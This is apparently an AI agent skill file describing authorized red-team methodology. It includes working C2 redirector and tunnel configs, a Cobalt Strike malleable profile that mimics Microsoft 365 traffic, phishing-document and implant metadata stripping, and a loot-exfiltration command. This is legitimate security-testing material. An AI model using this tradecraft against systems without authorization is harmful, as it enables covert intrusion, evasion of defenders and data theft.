---
name: offensive-advanced-redteam
description: 'Full-lifecycle red team operations methodology for authorized adversary
  simulation against mature defenders. Covers engagement planning (scope negotiation,
  rules of engagement, deconfliction with a trusted-agent model), tiered attack
  infrastructure (delivery T1, interactive C2 T2, long-haul persistence T3, each on
  separate domains/VPS/accounts with Nginx smart redirectors and Cloudflare tunnels),
  domain aging and categorization, malleable C2 profile design to blend with the target
  traffic (Office 365 API mimic, sleep/jitter/kill-date discipline), OPSEC (attribution
  avoidance, metadata stripping, tool-signature management, indicator tracking and
  cleanup), data handling with GPG encryption and forensic chain of custody, and
  structured reporting with MITRE ATT&CK heat maps and purple-team debrief. Spans
  assumed-breach, external-to-internal, insider-threat, and hybrid physical-cyber
  scenarios. Use when planning or executing a red team engagement, designing C2
  infrastructure, writing a malleable profile, or preparing an adversary-simulation
  report. Activates for red team, adversary simulation, C2 infrastructure, malleable
  profile, domain fronting, OPSEC, rules of engagement, and purple team.

  '
domain: cybersecurity
subdomain: red-teaming
tags:
- red-team
- C2
- malleable-profile
- OPSEC
- infrastructure
- adversary-simulation
- purple-team
- ATT&CK-T1583.001
- ATT&CK-T1071.001
- ATT&CK-T1102
version: 1.0.0
author: 'Kai Aizen (SnailSploit/Claude-Red, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1583.001
- T1583.006
- T1071.001
- T1102
- T1090.004
- T1070
related_skills:
- offensive-edr-evasion
- offensive-initial-access
- offensive-persistence
- offensive-lateral-movement
---
# Offensive: Advanced Red Team Operations

## When to Use

Use this skill when planning or executing a full adversary-simulation engagement -- not a
vulnerability scan or a time-boxed penetration test, but a sustained operation that tests
an organization's detection and response capabilities by pursuing a defined objective while
evading defenders. Red teaming maps to the entire MITRE ATT&CK lifecycle and requires
infrastructure, tradecraft, and OPSEC that vulnerability assessments never touch.

Four engagement scenarios, each with a different starting point:

- **External to internal** -- full kill chain from the internet (reconnaissance through
  exfiltration); tests every defensive layer.
- **Assumed breach** -- start with a workstation and standard-user creds; tests internal
  detection and response without burning time on initial access.
- **Insider threat** -- simulate a malicious employee; tests DLP, access controls, and
  behavioral analytics.
- **Hybrid physical-cyber** -- plant a network implant (drop box) during physical access
  and pivot from there; tests physical security alongside cyber defenses.

**Authorization:** the rules of engagement (ROE) are a signed legal document. No technique
executes until the ROE names it. Emergency contacts must be reachable 24/7 for
deconfliction.

## Prerequisites

- A signed ROE with scope, authorized techniques, notification thresholds, and legal shield
  referencing the relevant statute (CFAA, CMA, or local equivalent).
- Tiered infrastructure: at minimum two VPS (T2 interactive, T3 long-haul), two aged
  domains with valid TLS, and a redirector per domain.
- A C2 framework configured with a malleable profile matching the target's traffic patterns.
- Encrypted comms for operator coordination (Signal, Wire, or self-hosted Matrix).
- A secure evidence server with GPG-encrypted storage and access logging.

## The Red Team Gate (read first -- non-negotiable)

**An engagement without a signed ROE, a deconfliction plan, and separate-tier infrastructure
is a penetration test, not a red team operation.** The discipline is: plan before you hack,
attribute nothing to your real identity, and clean up every artifact you introduce.

**NOT a red team engagement:**
- Running tools from a single Kali VM with no redirector and your personal VPN -- every
  IoC points back to you, and defenders attribute the activity in minutes.
- Skipping the deconfliction plan -- when the SOC escalates to incident response and calls
  law enforcement, you need a trusted agent who can confirm your identity in real time.
- Leaving beacons with no kill date -- a forgotten callback months later creates legal
  liability and confuses the client's monitoring.

**IS a red team engagement:**
- Tiered infrastructure where burning T1 does not expose T2 or T3; aged domains
  categorized as "business" or "technology"; a malleable profile that passes proxy
  inspection; and a kill date on every beacon.
- A deconfliction log with timestamps, operator IDs, target hosts, techniques, and
  deconfliction codes shared with the trusted agent in near-real-time.
- A cleanup script that removes every artifact and an indicator appendix in the final
  report listing every IoC introduced.

## Workflow

### Step 1 -- Engagement planning and ROE

```text
ROE checklist:
  [ ] Authorization window (exact dates/hours)
  [ ] Authorized ATT&CK tactics (e.g. no physical, no supply chain)
  [ ] Notification thresholds (active threat actor found, CSAM, accidental damage)
  [ ] Emergency deconfliction contact (24/7 phone, not email)
  [ ] Legal shield (statute reference + explicit written authorization)
  [ ] Trusted agent(s) named on the defender side
  [ ] Code word for deconfliction queries
  [ ] Data handling: encryption standard, retention period, destruction method
```

### Step 2 -- Infrastructure build (tiered)

```bash
# Age a domain: register 14-30 days before engagement, stand up a landing page
sudo certbot certonly --standalone -d ops-portal.example.com
echo "<html><body>Operations Portal</body></html>" > /var/www/html/index.html
# Submit to categorization: sitereview.bluecoat.com, fortiguard.com/webfilter
# Verify after 7-10 days

# Smart redirector (Nginx): forward only traffic matching your C2 profile
cat > /etc/nginx/sites-available/redir.conf <<'NGINX'
server {
    listen 443 ssl;
    server_name ops-portal.example.com;
    ssl_certificate     /etc/letsencrypt/live/ops-portal.example.com/fullchain.pem;
    ssl_certificate_key /etc/letsencrypt/live/ops-portal.example.com/privkey.pem;
    location /api/v2/session {
        if ($http_user_agent !~* "Microsoft-Delivery-Optimization") {
            return 302 https://www.microsoft.com;
        }
        proxy_pass https://127.0.0.1:8443;
        proxy_ssl_verify off;
    }
    location / { return 302 https://www.microsoft.com; }
}
NGINX

# Team server binds to localhost only -- never expose directly
./teamserver 127.0.0.1 PASSWORD /path/to/malleable.profile
# Operator access via Cloudflare tunnel or SSH
cloudflared tunnel create redteam-mgmt
cloudflared tunnel run --url tcp://127.0.0.1:50050 redteam-mgmt
```

### Step 3 -- Malleable C2 profile

Study the target's legitimate traffic (from recon) and build a profile that blends:

```text
# Cobalt Strike malleable excerpt -- Microsoft 365 API blend
set sleeptime "60000";
set jitter    "37";
set useragent "Microsoft Office/16.0 (Windows NT 10.0; Microsoft Outlook 16.0)";
set host_stage "false";

http-get {
    set uri "/api/v2.0/me/messages";
    client {
        header "Accept" "application/json";
        metadata { base64url; prepend "ocp-client-id="; header "Cookie"; }
    }
    server {
        header "Content-Type" "application/json; odata.metadata=minimal";
        output { base64url; print; }
    }
}
```

| Beacon tier | Sleep | Jitter | Kill date | Use |
|-------------|-------|--------|-----------|-----|
| T2 interactive | 5-10 s | 30-50% | engagement end +7 d | Active operator sessions |
| T2 idle | 60-300 s | 30-50% | engagement end +7 d | Waiting for tasking |
| T3 long-haul | 12-24 h | 50% | engagement end +30 d | Persistence-only fallback |

### Step 4 -- OPSEC discipline

```bash
# Strip metadata from phishing documents
exiftool -all= phishing_doc.docx
exiftool phishing_doc.docx | grep -iE "author|creator|company"

# Strip build paths from compiled binaries
strip --strip-all implant
objcopy --remove-section=.note.gnu.build-id implant
```

Maintain an indicator log for every artifact introduced:

```text
2026-08-25T14:32Z | OPERATOR: alpha | ACTION: lateral-movement
  TARGET: 10.10.5.22 (WKSTN-FIN03) | TECHNIQUE: T1021.006 (WinRM)
  TOOL: evil-winrm via SOCKS | DECONF-CODE: REDTIGER-4482
```

### Step 5 -- Data handling and exfiltration

```bash
# Encrypt collected data immediately
tar czf - loot/ | gpg --symmetric --cipher-algo AES256 \
  --batch --passphrase-file engagement.key > loot.tar.gz.gpg
sha256sum loot.tar.gz.gpg > loot.tar.gz.gpg.sha256
scp loot.tar.gz.gpg operator@evidence.internal:/engagements/2026/
```

### Step 6 -- Cleanup and reporting

```powershell
# Remove all operator artifacts (run only after documenting in the engagement log)
Remove-Item -Force "C:\ProgramData\updater.exe"
Unregister-ScheduledTask -TaskName "WindowsUpdateCheck" -Confirm:$false
Remove-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "Updater"
```

Deliver: executive summary, attack narrative with timestamps, technical findings with
ATT&CK mapping, a detection heat map, a remediation roadmap, and an indicator appendix.
Conduct the purple-team debrief within one week.

## Infrastructure Tier Reference

| Tier | Purpose | Burn tolerance | Rebuild time | Example |
|------|---------|---------------|-------------|---------|
| T1 Delivery | Phishing, payload hosting | High (expect burn) | Hours | Aged domain + Mailgun |
| T2 Short-haul C2 | Interactive sessions | Medium | Hours-days | VPS + Nginx + CF tunnel |
| T3 Long-haul C2 | Persistence callbacks | Low (protect) | Days-weeks | DNS-over-HTTPS beacon |

## Validation Gate (before reporting)

1. **What did you achieve?** State the objective and whether it was met (e.g., "Domain
   Admin obtained," "target database exfiltrated," "physical access to server room").
   Show the evidence chain: initial access -> privilege escalation -> objective.
2. **What does the target lose?** Translate technical findings into business impact.
   "Domain Admin" means "full access to all corporate data, email, and identity systems."
3. **Reproducible and documented?** The attack narrative, infrastructure details, IoC
   appendix, and cleanup confirmation are complete. Another operator can follow the
   narrative. The client can verify every artifact was removed.

## Key Concepts

| Term | Definition |
|------|-----------|
| **ROE** | Rules of Engagement -- signed legal document authorizing specific techniques within a defined window |
| **Deconfliction** | Real-time process for defenders to verify whether observed activity is the red team or a real threat |
| **Malleable profile** | C2 traffic template that mimics legitimate application traffic to evade network inspection |
| **Kill date** | Hard expiration on an implant; prevents callbacks after the engagement window closes |
| **Tiered infrastructure** | Separating delivery, interactive C2, and persistence C2 so burning one does not expose the others |

## Tools & Systems

- **Cobalt Strike / Mythic / Sliver** -- C2 frameworks with malleable profile support
- **Nginx** -- smart redirector with URI/User-Agent filtering
- **Cloudflare Tunnels** -- secure operator access to team servers without port exposure
- **certbot** -- free TLS certificates for C2 domains
- **exiftool** -- metadata stripping from phishing documents
- **GPG** -- evidence encryption for chain-of-custody compliance

## Common Pitfalls

- **Reusing infrastructure across engagements.** Every engagement needs fresh domains,
  VPS, and operator accounts. Shared infrastructure creates cross-engagement attribution.
- **Team server exposed to the internet.** Bind to 127.0.0.1 and access via tunnel. An
  exposed team server is a single point of failure and attribution.
- **Zero-sleep beacons left running overnight.** Statistical timing analysis detects
  perfectly periodic callbacks. Use jitter and increase sleep when idle.
- **No kill date.** A beacon calling back six months after the engagement creates legal
  exposure and confuses the client's SOC.
- **Skipping the purple-team debrief.** The report is paper; the debrief is where
  detection gaps actually get fixed.

## Related Skills & Chains

- **offensive-edr-evasion** -- defense evasion is one phase of the engagement lifecycle;
  this skill provides the techniques.
- **offensive-initial-access** -- the entry vector that starts the engagement's attack
  chain.
- **offensive-persistence** -- maintaining access across reboots and credential rotations.
- **offensive-lateral-movement** -- moving from the initial foothold to the objective
  target.

---
*Adapted under MIT from Claude-Red (github.com/SnailSploit/Claude-Red, author Kai Aizen /
SnailSploit), re-authored into Hannibal's skill format. Methodology synthesized from MITRE
ATT&CK, SpecterOps red team operations courses, and the CISA Red Team Sharing Guide.*
